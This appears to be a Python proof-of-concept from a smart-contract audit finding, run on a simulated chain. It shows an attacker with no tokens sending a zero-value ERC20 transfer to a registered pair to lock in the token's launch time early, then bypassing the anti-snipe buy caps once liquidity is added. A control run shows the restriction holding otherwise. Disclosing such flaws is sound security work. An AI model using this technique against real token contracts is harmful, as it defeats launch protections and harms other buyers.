"""
FINDING 1 PoC: unprivileged, zero-capital, permanent seizure of `launchTime`
via a 0-value ERC20 transfer to a registered pair.
"""
import os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from poc import *

DAY = 86400
c = Chain()

print("=== Deploy: owner deploys MMToken, mock pair, price feed ===")
mm = c.deploy('MMToken', ('string', 'string', 'address', 'address'),
              ('MM Token', 'MM', NFT, OPS))
pair = c.deploy('MockPair')
print(f"  MMToken @ {mm}\n  MockPair @ {pair}")

(sup,) = c.call(OWNER, mm, 'totalSupply()', ret_types=('uint256',))
(obal,) = c.call(OWNER, mm, 'balanceOf(address)', ('address',), (OWNER,), ('uint256',))
print(f"  totalSupply = {sup/1e18:,.0f} MM   owner balance = {obal/1e18:,.0f} MM")

print("\n=== Owner sets up the anti-snipe launch exactly as documented ===")
# Two contiguous phases: tier1 (Contributor) 3 days cap 1M MM, tier2 (Pioneer) 4 days cap 500k MM
c.call(OWNER, mm, 'setTiers(uint256[],uint256[])', ('uint256[]', 'uint256[]'),
       ([3 * DAY, 4 * DAY], [1_000_000 * 10**18, 500_000 * 10**18]))
(rp,) = c.call(OWNER, mm, 'restrictionPeriod()', ret_types=('uint256',))
print(f"  setTiers -> restrictionPeriod = {rp/DAY:.0f} days")

c.call(OWNER, mm, 'batchSetWhitelistTier(address[],uint8)', ('address[]', 'uint8'), ([WL], 1))
print(f"  whitelisted {WL[:10]}... as tier 1")

# Owner registers the pair FIRST -- required for the documented launch auto-stamp to fire
# on the liquidity add ("AUTO-STAMPED on the first inflow of MM into a registered pair").
c.call(OWNER, mm, 'setPair(address,bool)', ('address', 'bool'), (pair, True))
(is_pair,) = c.call(OWNER, mm, 'isPair(address)', ('address',), (pair,), ('bool',))
(lt,) = c.call(OWNER, mm, 'launchTime()', ret_types=('uint256',))
print(f"  setPair -> isPair[pair] = {is_pair};  launchTime = {lt} (not launched yet, no liquidity)")

print("\n=== ATTACK: attacker holds ZERO MM and ZERO capital ===")
(abal,) = c.call(ATTACKER, mm, 'balanceOf(address)', ('address',), (ATTACKER,), ('uint256',))
print(f"  attacker MM balance = {abal}")
ok, err = c.try_call(ATTACKER, mm, 'transfer(address,uint256)', ('address', 'uint256'), (pair, 0))
print(f"  attacker calls mm.transfer(pair, 0)  -> success = {ok} {decode_err(err) if not ok else ''}")

(lt,) = c.call(OWNER, mm, 'launchTime()', ret_types=('uint256',))
(launched,) = c.call(OWNER, mm, 'launched()', ret_types=('bool',))
print(f"  launchTime = {lt}  (block.timestamp = {c.ts})  launched() = {launched}")
assert lt == c.ts and lt != 0, "stamp did not happen"

print("\n=== Owner can never fix it: launchTime is write-once ===")
ok, err = c.try_call(OWNER, mm, 'setLaunchTime(uint256)', ('uint256',), (c.ts + 30 * DAY,))
print(f"  owner setLaunchTime(now+30d) -> success = {ok}  revert = {decode_err(err)}")

print("\n=== Attacker waits out the 7-day restriction window (no liquidity exists yet) ===")
c.warp(8 * DAY)
(bra,) = c.call(OWNER, mm, 'buyRestrictionActive()', ret_types=('bool',))
print(f"  t = launch + 8 days -> buyRestrictionActive() = {bra}")

print("\n=== NOW the owner adds the real initial liquidity and opens trading ===")
c.call(OWNER, mm, 'transfer(address,uint256)', ('address', 'uint256'),
       (pair, 10_000_000 * 10**18))
(pbal,) = c.call(OWNER, mm, 'balanceOf(address)', ('address',), (pair,), ('uint256',))
print(f"  pair MM reserve = {pbal/1e18:,.0f} MM")

print("\n=== Non-whitelisted attacker buys at launch - anti-snipe is GONE ===")
ok, err = c.try_call(ATTACKER, pair, 'buy(address,address,uint256)',
                     ('address', 'address', 'uint256'), (mm, ATTACKER, 5_000_000 * 10**18))
(abal,) = c.call(ATTACKER, mm, 'balanceOf(address)', ('address',), (ATTACKER,), ('uint256',))
(tier,) = c.call(OWNER, mm, 'whitelistTier(address)', ('address',), (ATTACKER,), ('uint8',))
print(f"  attacker whitelistTier = {tier} (NOT whitelisted)")
print(f"  buy 5,000,000 MM -> success = {ok} {decode_err(err) if not ok else ''}")
print(f"  attacker MM balance = {abal/1e18:,.0f} MM  (tier-1 cap was 1,000,000 MM)")
assert abal > 1_000_000 * 10**18, "cap should have been bypassed"

print("\n=== Control: same launch WITHOUT the attacker's 0-value transfer ===")
c2 = Chain()
mm2 = c2.deploy('MMToken', ('string', 'string', 'address', 'address'), ('MM', 'MM', NFT, OPS))
pair2 = c2.deploy('MockPair')
c2.call(OWNER, mm2, 'setTiers(uint256[],uint256[])', ('uint256[]', 'uint256[]'),
        ([3 * DAY, 4 * DAY], [1_000_000 * 10**18, 500_000 * 10**18]))
c2.call(OWNER, mm2, 'batchSetWhitelistTier(address[],uint8)', ('address[]', 'uint8'), ([WL], 1))
c2.call(OWNER, mm2, 'setPair(address,bool)', ('address', 'bool'), (pair2, True))
c2.warp(8 * DAY)  # same 8 days pass, but nobody stamped launchTime
c2.call(OWNER, mm2, 'transfer(address,uint256)', ('address', 'uint256'), (pair2, 10_000_000 * 10**18))
(lt2,) = c2.call(OWNER, mm2, 'launchTime()', ret_types=('uint256',))
(bra2,) = c2.call(OWNER, mm2, 'buyRestrictionActive()', ret_types=('bool',))
print(f"  launchTime stamped by the liquidity add = {lt2}; buyRestrictionActive() = {bra2}")
ok2, err2 = c2.try_call(ATTACKER, pair2, 'buy(address,address,uint256)',
                        ('address', 'address', 'uint256'), (mm2, ATTACKER, 5_000_000 * 10**18))
print(f"  attacker buy -> success = {ok2}  revert = {decode_err(err2)}")
assert not ok2, "control case should block the attacker"
print("\n  => Restriction works when launchTime is honest; the 0-value transfer destroys it.")
